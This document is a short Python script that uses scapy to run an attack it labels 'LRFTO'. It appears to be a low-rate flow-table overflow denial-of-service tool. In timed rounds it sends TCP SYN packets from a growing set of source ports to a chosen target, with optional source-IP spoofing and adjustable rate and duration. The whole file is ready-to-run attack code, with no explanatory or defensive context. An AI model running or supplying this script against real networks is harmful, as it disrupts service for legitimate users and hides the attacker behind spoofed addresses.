#!/usr/bin/env python3
import argparse,random,time
from scapy.all import IP,TCP,Raw,send,conf
p=argparse.ArgumentParser(); p.add_argument("--dst",required=True); p.add_argument("--dport",type=int,default=80); p.add_argument("--src"); p.add_argument("--iface"); p.add_argument("--ap-min",type=float,default=5); p.add_argument("--ap-max",type=float,default=8); p.add_argument("--as-step",type=int,default=75); p.add_argument("--mas",type=int,default=4000); p.add_argument("--pkt-size",type=int,default=100); p.add_argument("--duration",type=float,default=240); p.add_argument("--base-port",type=int,default=20000); a=p.parse_args()
if a.ap_min<=0 or a.ap_min>a.ap_max or a.as_step<1 or a.mas<1: p.error("invalid AP/AS/MAS")
conf.verb=0; ports=[]; sport=a.base_port; start=time.time(); rnd=0
print(f"[LRFTO] target={a.dst}:{a.dport} AP=[{a.ap_min},{a.ap_max}] AS={a.as_step} MAS={a.mas}")
while time.time()-start<a.duration and len(ports)<a.mas:
    rnd+=1; ap=random.uniform(a.ap_min,a.ap_max)
    for old in ports:
        q=IP(dst=a.dst)/TCP(sport=old,dport=a.dport,flags="S")/Raw(load=b"R")
        if a.src: q[IP].src=a.src
        send(q,iface=a.iface,verbose=0)
    add=min(a.as_step,a.mas-len(ports))
    for _ in range(add):
        if sport>65535: raise SystemExit("source port range exhausted")
        q=IP(dst=a.dst)/TCP(sport=sport,dport=a.dport,flags="S")/Raw(load=b"A"*max(0,a.pkt_size-41))
        if a.src: q[IP].src=a.src
        send(q,iface=a.iface,verbose=0); ports.append(sport); sport+=1
    print(f"[round {rnd}] total={len(ports)} new={add} next_AP={ap:.2f}s"); time.sleep(ap)
print(f"[LRFTO] finished ports={len(ports)} rounds={rnd} elapsed={time.time()-start:.1f}s")
